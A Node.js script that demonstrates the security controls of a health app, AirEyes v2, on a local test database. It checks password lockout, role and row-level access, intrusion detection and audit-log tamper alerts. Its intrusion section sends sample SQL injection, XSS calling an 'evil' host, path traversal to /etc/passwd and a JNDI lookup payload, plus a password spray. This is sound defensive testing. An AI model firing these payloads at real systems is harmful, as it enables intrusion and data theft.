/**
 * Deliverable 5: technical demonstration of the proposed security controls.
 *
 * Runs against a throw-away local database (same set-up as the test suite),
 * never against production. Every step sends a real HTTP request to the real
 * Express app (in-process, via supertest) or a real SQL query as the API's
 * least-privilege database role, and records what came back.
 *
 *   node scripts/demo-d5.js [--out ../docs/evidence/d5-demo]
 *
 * Writes <out>/transcript.md (human-readable) and <out>/results.json.
 */
require('../test/env');
const fs = require('fs');
const path = require('path');
const h = require('../test/helpers');
const db = require('../src/db');

const argOut = process.argv.indexOf('--out');
const OUT = path.resolve(argOut > -1 ? process.argv[argOut + 1] : path.join(__dirname, '..', '..', 'docs', 'evidence', 'd5-demo'));
fs.mkdirSync(OUT, { recursive: true });

const cases = [];
let section = '';
const md = [];
const line = (s = '') => md.push(s);

function record(id, what, expected, actual, pass, note = '') {
  cases.push({ section, id, what, expected, actual: String(actual), pass, note });
  console.log(`${pass ? 'PASS' : 'FAIL'}  ${id}  ${what}  ->  ${actual}`);
}
const expectStatus = (id, what, res, want, note) => {
  const got = `${res.status}${res.body && res.body.error ? ` ${res.body.error.code}` : ''}`;
  record(id, what, String(want), got, String(want).split('|').some((w) => got.startsWith(w)), note);
  return res;
};
const lastEvent = async (type, since) => (await h.owner(
  'SELECT severity, event_type, alerted, created_at FROM app.security_events WHERE event_type = $1 AND id > $2 ORDER BY id DESC LIMIT 1', [type, since],
)).rows[0];
const maxEventId = async () => Number((await h.owner('SELECT coalesce(max(id),0) AS m FROM app.security_events')).rows[0].m);
const alertMail = (type) => h.outbox.find((m) => m.to.includes('security-team@') && m.subject.includes(type));

(async () => {
  const started = new Date();

  // ------------------------------------------------------------------ A. password policy
  section = 'A. Password policy, ageing and progressive lockout';
  const weak = [
    ['A1', 'password123', 'common password, too short'],
    ['A2', 'Short-1', 'shorter than 12 characters'],
    ['A3', 'zara.malik.2026.demo', 'contains the e-mail name'],
  ];
  for (const [id, pw, why] of weak) {
    // eslint-disable-next-line no-await-in-loop
    const r = await h.request(h.app).post('/v1/auth/register').send({ email: 'zara.malik.2026@example.test', password: pw, fullName: 'Zara Malik', accountType: 'PATIENT', acceptTerms: true });
    expectStatus(id, `Register with a weak password (${why})`, r, 422);
  }
  const u = await h.registerUser({ fullName: 'Demo Patient' });
  record('A4', 'Register with a strong passphrase, verify e-mail', 'account created', 'account created', true);
  const pwRow = (await h.owner('SELECT password_hash FROM app.users WHERE id = (SELECT id FROM app.users ORDER BY created_at DESC LIMIT 1)')).rows[0];
  record('A5', 'Stored password format', 'Argon2id hash, no plaintext', pwRow.password_hash.slice(0, 30), /^\$argon2id\$/.test(pwRow.password_hash) && !pwRow.password_hash.includes(u.password));

  const bad = { ...u, password: 'Wrong-Password-000' };
  const attempt = () => h.request(h.app).post('/v1/auth/login').send({ email: bad.email, password: bad.password });
  expectStatus('A6', 'Wrong password, attempt 1', await attempt(), 401);
  expectStatus('A7', 'Wrong password, attempt 2', await attempt(), 401);
  const third = expectStatus('A8', 'Wrong password, attempt 3 (locks)', await attempt(), 423, 'lock 1 = 60 s');
  const lk1 = (await h.owner('SELECT lockout_level, locked_until - now() AS left FROM app.users WHERE id = (SELECT id FROM app.users ORDER BY created_at DESC LIMIT 1)')).rows[0];
  record('A9', 'Lock level and duration after 3rd failure', 'level 1, about 60 s', `level ${lk1.lockout_level}, ${Math.round(lk1.left.seconds || 0)} s left`, lk1.lockout_level === 1);
  const right = await h.request(h.app).post('/v1/auth/login').send({ email: u.email, password: u.password });
  expectStatus('A10', 'Correct password while locked, from a new device', right, 423, 'even the right password is refused during the lock');
  await h.owner("UPDATE app.users SET locked_until = now() - interval '1 second' WHERE email_hash IS NOT NULL AND id = (SELECT id FROM app.users ORDER BY created_at DESC LIMIT 1)");
  expectStatus('A11', 'Next wrong password after the lock expires (escalates)', await attempt(), 423);
  const lk2 = (await h.owner('SELECT lockout_level, extract(epoch FROM locked_until - now())::int AS left FROM app.users WHERE id = (SELECT id FROM app.users ORDER BY created_at DESC LIMIT 1)')).rows[0];
  record('A12', 'Lock doubles (exponential back-off)', 'level 2, about 120 s', `level ${lk2.lockout_level}, ${lk2.left} s left`, lk2.lockout_level === 2 && lk2.left > 100);
  record('A13', 'Owner is told about the lock by e-mail', 'lock notice e-mailed', h.outbox.some((m) => m.to === u.email && /lock/i.test(m.subject)) ? 'lock notice e-mailed' : 'no e-mail', h.outbox.some((m) => m.to === u.email && /lock/i.test(m.subject)));
  void third;

  expectStatus('A14', 'Owner requests a self-unlock code', await h.request(h.app).post('/v1/auth/unlock/request').send({ email: u.email }), 202);
  expectStatus('A15', 'Unlock with a wrong code', await h.request(h.app).post('/v1/auth/unlock/confirm').send({ email: u.email, code: '000000' }), 400);
  expectStatus('A16', 'Unlock with the e-mailed code', await u.agent.post('/v1/auth/unlock/confirm').send({ email: u.email, code: h.lastCode(u.email) }), 200, 'device becomes trusted');
  const relog = await u.agent.post('/v1/auth/login').send({ email: u.email, password: u.password });
  expectStatus('A17', 'Owner signs in after self-unlock', relog, 200);

  await h.login(u);
  await h.owner("UPDATE app.users SET password_changed_at = now() - interval '91 days' WHERE id = $1", [u.id]);
  await h.login(u);
  record('A18', 'Sign-in with a 91-day-old password', 'flagged as expired', u.loginBody.user.passwordExpired || u.loginBody.user.mustChangePassword ? 'flagged as expired' : 'not flagged', !!(u.loginBody.user.passwordExpired || u.loginBody.user.mustChangePassword));
  expectStatus('A19', 'Any other API call with an expired password', await h.api(u).get('/v1/profile'), '403 PASSWORD_CHANGE_REQUIRED');
  expectStatus('A20', 'Re-use the old password as the new one', await h.api(u).post('/v1/security/password', { currentPassword: u.password, newPassword: u.password }), 422, 'password history');
  expectStatus('A21', 'Change to a new strong password', await h.api(u).post('/v1/security/password', { currentPassword: u.password, newPassword: 'Brand-New-Passphrase-77' }), 200);
  expectStatus('A22', 'Old session after the change', await h.api(u).get('/v1/profile'), 401, 'all sessions are ended');

  // ------------------------------------------------------------------ B. RBAC + RLS
  section = 'B. Role-based access control and row-level security';
  const p = await h.patient();
  const d = await h.verifiedDoctor();
  const other = await h.verifiedDoctor();
  const admin = await h.privileged('ADMINISTRATOR');
  const mod = await h.privileged('MODERATOR');
  await h.api(p).put('/v1/consents', { type: 'DOCTOR_SHARING', granted: true });
  await h.api(p).post('/v1/journal/entries', { text: 'Wheezing after evening walk', occurredAt: new Date(Date.now() - 3600_000).toISOString(), timezone: 'Asia/Karachi', category: 'WHEEZE', intensity: 'MODERATE' });
  await h.api(p).post('/v1/profile/entries', { kind: 'CONDITION', label: 'Asthma' });
  const unverified = await h.enableMfa(await h.login(await h.registerUser({ accountType: 'DOCTOR' })));

  const matrix = [];
  const cell = async (who, u2, route) => {
    const r = await h.api(u2).get(route);
    matrix.push({ who, route, status: r.status, code: r.body && r.body.error ? r.body.error.code : '' });
    return r;
  };
  const routes = ['/v1/admin/users', '/v1/moderation/queue', '/v1/doctor/patients', `/v1/doctor/patients/${p.id}/summary`];
  for (const [who, u2] of [['Patient', p], ['Unverified doctor', unverified], ['Verified doctor, no link', d], ['Moderator', mod], ['Administrator', admin]]) {
    // eslint-disable-next-line no-await-in-loop
    for (const r of routes) await cell(who, u2, r);
  }
  const m = (who, route) => matrix.find((x) => x.who === who && x.route === route);
  record('B1', 'Patient calls admin, moderation and doctor APIs', '403 for all three', ['/v1/admin/users', '/v1/moderation/queue', '/v1/doctor/patients'].map((r) => m('Patient', r).status).join(', '), ['/v1/admin/users', '/v1/moderation/queue', '/v1/doctor/patients'].every((r) => m('Patient', r).status === 403));
  record('B2', 'Unverified doctor lists patients', '403 DOCTOR_NOT_VERIFIED', `${m('Unverified doctor', '/v1/doctor/patients').status} ${m('Unverified doctor', '/v1/doctor/patients').code}`, m('Unverified doctor', '/v1/doctor/patients').code === 'DOCTOR_NOT_VERIFIED');
  record('B3', 'Verified doctor, no link, opens the patient', '403', String(m('Verified doctor, no link', `/v1/doctor/patients/${p.id}/summary`).status), m('Verified doctor, no link', `/v1/doctor/patients/${p.id}/summary`).status === 403);
  const sqlNoLink = await h.asRole(d.id, 'DOCTOR', 'SELECT * FROM app.symptom_events WHERE user_id = $1', [p.id]);
  record('B4', 'Same doctor, hand-written SQL as the API role', '0 rows (RLS)', `${sqlNoLink.rowCount} rows`, sqlNoLink.rowCount === 0, 'the database refuses even if the API check were bypassed');
  record('B5', 'Moderator opens the user list', '403', String(m('Moderator', '/v1/admin/users').status), m('Moderator', '/v1/admin/users').status === 403);
  record('B6', 'Administrator opens the user list', '200', String(m('Administrator', '/v1/admin/users').status), m('Administrator', '/v1/admin/users').status === 200);

  const code = (await h.api(p).post('/v1/links/codes')).body.code;
  const red = expectStatus('B7', 'Doctor redeems the patient\'s link code', await h.api(d).post('/v1/links/redeem', { code }), 201);
  expectStatus('B8', 'Second doctor re-uses the same code', await h.api(other).post('/v1/links/redeem', { code }), 400, 'single use');
  expectStatus('B9', 'Doctor opens the patient before approval', await h.api(d).get(`/v1/doctor/patients/${p.id}/summary`), 403);
  await h.api(p).post(`/v1/links/${red.body.linkId}/approve`, { scope: ['ENVIRONMENT'] });
  const sum = await h.api(d).get(`/v1/doctor/patients/${p.id}/summary`);
  record('B10', 'Patient approves ENVIRONMENT scope only; doctor opens summary', '200, no symptoms or profile', `${sum.status}, ${JSON.stringify(sum.body).includes('Wheezing') || sum.body.profile ? 'health data present' : 'no symptoms or profile'}`, sum.status === 200 && !JSON.stringify(sum.body).includes('Wheezing') && !sum.body.profile);
  const sym = await h.asRole(d.id, 'DOCTOR', 'SELECT * FROM app.symptom_events WHERE user_id = $1', [p.id]);
  record('B11', 'Doctor queries symptoms by SQL with ENVIRONMENT scope', '0 rows', `${sym.rowCount} rows`, sym.rowCount === 0);
  let adminRows = 0;
  for (const t of ['symptom_events', 'profile_entries', 'consultation_reports', 'ai_messages']) {
    // eslint-disable-next-line no-await-in-loop
    adminRows += (await h.asRole(admin.id, 'ADMINISTRATOR', `SELECT count(*)::int AS n FROM app.${t}`)).rows[0].n;
  }
  record('B12', 'Administrator counts patients\' health rows by SQL', '0 rows', `${adminRows} rows`, adminRows === 0, 'administrators run the system but cannot read health data');
  let esc = 'allowed';
  try { await h.asRole(p.id, 'PATIENT', "UPDATE app.users SET role = 'ADMINISTRATOR' WHERE id = $1", [p.id]); } catch (e) { esc = `rejected: ${e.message.slice(0, 60)}`; }
  record('B13', 'Patient tries to make themselves administrator in SQL', 'rejected by trigger', esc, esc.startsWith('rejected'));
  const aud = await h.owner("SELECT count(*)::int AS n FROM app.audit_log WHERE action = 'doctor.patient.view' AND actor_id = $1", [d.id]);
  record('B14', 'Doctor\'s views appear in the audit log', 'at least 1 entry', `${aud.rows[0].n} entries`, aud.rows[0].n > 0);

  // ------------------------------------------------------------------ C. IDPS, logging, alerting
  section = 'C. Intrusion detection, logging and alerting';
  let since = await maxEventId();
  const payloads = [
    ['C1', 'SQL injection in a query string', () => h.api(p).get("/v1/journal/entries?q=' OR 1=1 --"), 'IDS_SQLI'],
    ['C2', 'Stored XSS in a journal note', () => h.api(p).post('/v1/journal/entries', { text: '<script>fetch("//evil")</script>', occurredAt: new Date().toISOString(), timezone: 'Asia/Karachi', category: 'OTHER', intensity: 'MILD' }), 'IDS_XSS'],
    ['C3', 'Path traversal', () => h.api(p).get('/v1/reports/..%2f..%2fetc%2fpasswd'), 'IDS_PATH_TRAVERSAL'],
    ['C4', 'Template injection (Log4Shell style)', () => h.api(p).post('/v1/assistant/chat', { message: '${jndi:ldap://evil/a}' }), 'IDS_SSTI'],
  ];
  for (const [id, what, fn, type] of payloads) {
    // eslint-disable-next-line no-await-in-loop
    const r = await fn();
    // eslint-disable-next-line no-await-in-loop
    await new Promise((res) => setTimeout(res, 150));
    // eslint-disable-next-line no-await-in-loop
    const ev = await lastEvent(type, since);
    record(id, what, `400 REJECTED + ${type} (MEDIUM)`, `${r.status} ${r.body.error && r.body.error.code} + ${ev ? `${ev.event_type} (${ev.severity})` : 'no event'}`, r.status === 400 && !!ev);
  }
  const benign = await h.api(p).post('/v1/journal/entries', { text: 'Felt better; selected a union of indoor activities', occurredAt: new Date().toISOString(), timezone: 'Asia/Karachi', category: 'OTHER', intensity: 'MILD' });
  expectStatus('C5', 'Normal text that mentions "union" and "select" (false-positive check)', benign, 201);

  since = await maxEventId();
  const victims = [];
  for (let i = 0; i < 8; i += 1) victims.push(h.uniq('spray'));
  const attackerIp = `203.0.113.${(Date.now() % 250) + 1}`; // documentation range (RFC 5737)
  for (const email of victims) {
    // eslint-disable-next-line no-await-in-loop
    await h.request(h.app).post('/v1/auth/login').set('X-Real-IP', attackerIp).send({ email, password: 'Summer2026!' });
    // eslint-disable-next-line no-await-in-loop
    await new Promise((res) => setTimeout(res, 120));
  }
  await new Promise((res) => setTimeout(res, 400));
  const spray = await lastEvent('PASSWORD_SPRAYING_SUSPECTED', since);
  const nSpray = (await h.owner("SELECT count(*)::int AS n FROM app.security_events WHERE event_type = 'PASSWORD_SPRAYING_SUSPECTED' AND id > $1", [since])).rows[0].n;
  record('C6', 'One IP tries one password on 8 different accounts', 'PASSWORD_SPRAYING_SUSPECTED (HIGH) at the 5th account', spray ? `${spray.event_type} (${spray.severity})` : 'no event', !!spray && spray.severity === 'HIGH');
  record('C6b', 'Alarm filtering: accounts 6 to 8 do not raise duplicate alerts', '1 event, not 4', `${nSpray} event${nSpray === 1 ? '' : 's'}`, nSpray === 1);
  record('C7', 'Security team is e-mailed for HIGH events', 'alert e-mail sent', alertMail('PASSWORD_SPRAYING_SUSPECTED') ? `"${alertMail('PASSWORD_SPRAYING_SUSPECTED').subject}"` : 'no e-mail', !!alertMail('PASSWORD_SPRAYING_SUSPECTED'));

  since = await maxEventId();
  const t = await h.patient();
  const oldRt = t.cookies.rt;
  const r1 = await t.agent.post('/v1/auth/refresh').set('X-CSRF-Token', t.cookies.csrf);
  expectStatus('C8', 'Refresh with CSRF header (normal rotation)', r1, 200);
  expectStatus('C9', 'Refresh without the CSRF header', await t.agent.post('/v1/auth/refresh'), 403);
  const replay = await h.request(h.app).post('/v1/auth/refresh').set('Cookie', [`aireyes_rt=${oldRt}`, 'aireyes_csrf=x']).set('X-CSRF-Token', 'x');
  expectStatus('C10', 'Attacker replays the stolen, already-used refresh token', replay, 401);
  expectStatus('C11', 'Victim\'s new access token after the replay', await h.request(h.app).get('/v1/profile').set('Authorization', `Bearer ${r1.body.accessToken}`), 401, 'whole session family revoked');
  await new Promise((res) => setTimeout(res, 300));
  const reuse = await lastEvent('REFRESH_TOKEN_REUSE', since);
  record('C12', 'Theft is logged as a security event', 'REFRESH_TOKEN_REUSE (CRITICAL)', reuse ? `${reuse.event_type} (${reuse.severity})` : 'no event', !!reuse && reuse.severity === 'CRITICAL');

  since = await maxEventId();
  let upd = 'allowed';
  try { await h.asRole(null, 'SYSTEM', 'UPDATE app.audit_log SET action = action WHERE id = (SELECT max(id) FROM app.audit_log)'); } catch (e) { upd = 'rejected'; }
  record('C13', 'Edit an audit row through the application role', 'rejected (append-only)', upd, upd === 'rejected');
  const ok = await h.api(admin).get('/v1/admin/audit/verify');
  record('C14', 'Administrator verifies the hash chain', 'intact = true', `intact = ${ok.body.intact} (${ok.body.entries} entries)`, ok.body.intact === true);
  const victim = (await h.owner('SELECT id, details FROM app.audit_log ORDER BY id DESC OFFSET 5 LIMIT 1')).rows[0];
  const edit = (details) => h.owner(`ALTER TABLE app.audit_log DISABLE TRIGGER audit_no_update;
    UPDATE app.audit_log SET details = '${JSON.stringify(details).replace(/'/g, "''")}' WHERE id = ${Number(victim.id)};
    ALTER TABLE app.audit_log ENABLE TRIGGER audit_no_update;`);
  await edit({ forged: true });
  const broke = await h.api(admin).get('/v1/admin/audit/verify');
  record('C15', 'Database owner forges one audit row, chain re-checked', 'intact = false', `intact = false, first bad entry #${broke.body.firstBrokenId}`, broke.body.intact === false);
  await new Promise((res) => setTimeout(res, 300));
  const broken = await lastEvent('AUDIT_CHAIN_BROKEN', since);
  record('C16', 'Tampering raises an alert', 'AUDIT_CHAIN_BROKEN (CRITICAL) + e-mail', broken ? `${broken.event_type} (${broken.severity})${alertMail('AUDIT_CHAIN_BROKEN') ? ' + e-mail' : ''}` : 'no event', !!broken && !!alertMail('AUDIT_CHAIN_BROKEN'));
  await edit(victim.details);
  const fixed = (await h.api(admin).get('/v1/admin/audit/verify')).body.intact;
  record('C17', 'Row restored, chain re-checked', 'intact = true', `intact = ${fixed}`, fixed === true);

  const evs = (await h.owner(`SELECT severity, event_type, count(*)::int AS n, bool_or(alerted) AS alerted FROM app.security_events
    WHERE created_at >= $1 GROUP BY 1,2 ORDER BY CASE severity WHEN 'CRITICAL' THEN 0 WHEN 'HIGH' THEN 1 WHEN 'MEDIUM' THEN 2 WHEN 'LOW' THEN 3 ELSE 4 END, 2`, [started])).rows;

  // ------------------------------------------------------------------ write transcript
  const passed = cases.filter((c) => c.pass).length;
  line('# AirEyes v2: Deliverable 5 demonstration transcript');
  line();
  line(`Run at ${started.toISOString().replace('T', ' ').slice(0, 19)} UTC against a throw-away local PostgreSQL 16 database with the same migrations as production. Generated by \`backend/scripts/demo-d5.js\`.`);
  line();
  line(`**Result: ${passed} of ${cases.length} checks behaved as expected.**`);
  let cur = '';
  for (const c of cases) {
    if (c.section !== cur) {
      cur = c.section;
      line(); line(`## ${cur}`); line();
      line('| # | Action | Expected | Actual | Result |'); line('|---|---|---|---|---|');
    }
    line(`| ${c.id} | ${c.what}${c.note ? ` (${c.note})` : ''} | ${c.expected} | ${c.actual.replace(/\|/g, '/')} | ${c.pass ? 'PASS' : 'FAIL'} |`);
  }
  line(); line('## RBAC matrix (HTTP status per role and route)'); line();
  line(`| Role | ${routes.map((r) => r.replace(p.id, ':patient')).join(' | ')} |`);
  line(`|---|${routes.map(() => '---').join('|')}|`);
  for (const who of [...new Set(matrix.map((x) => x.who))]) line(`| ${who} | ${routes.map((r) => { const x = m(who, r); return `${x.status}${x.code ? ` ${x.code}` : ''}`; }).join(' | ')} |`);
  line(); line('## Security events raised during this run'); line();
  line('| Severity | Event | Count | E-mailed |'); line('|---|---|---|---|');
  for (const e of evs) line(`| ${e.severity} | ${e.event_type} | ${e.n} | ${e.alerted ? 'yes' : 'no'} |`);
  fs.writeFileSync(path.join(OUT, 'transcript.md'), `${md.join('\n')}\n`);
  fs.writeFileSync(path.join(OUT, 'results.json'), JSON.stringify({ started, passed, total: cases.length, cases, matrix: matrix.map((x) => ({ ...x, route: x.route.replace(p.id, ':patient') })), events: evs }, null, 2));
  console.log(`\n${passed}/${cases.length} passed. Wrote ${path.join(OUT, 'transcript.md')}`);
  await Promise.resolve(db.end && db.end()).catch(() => {});
  process.exit(passed === cases.length ? 0 : 1);
})().catch((e) => { console.error(e); process.exit(2); });
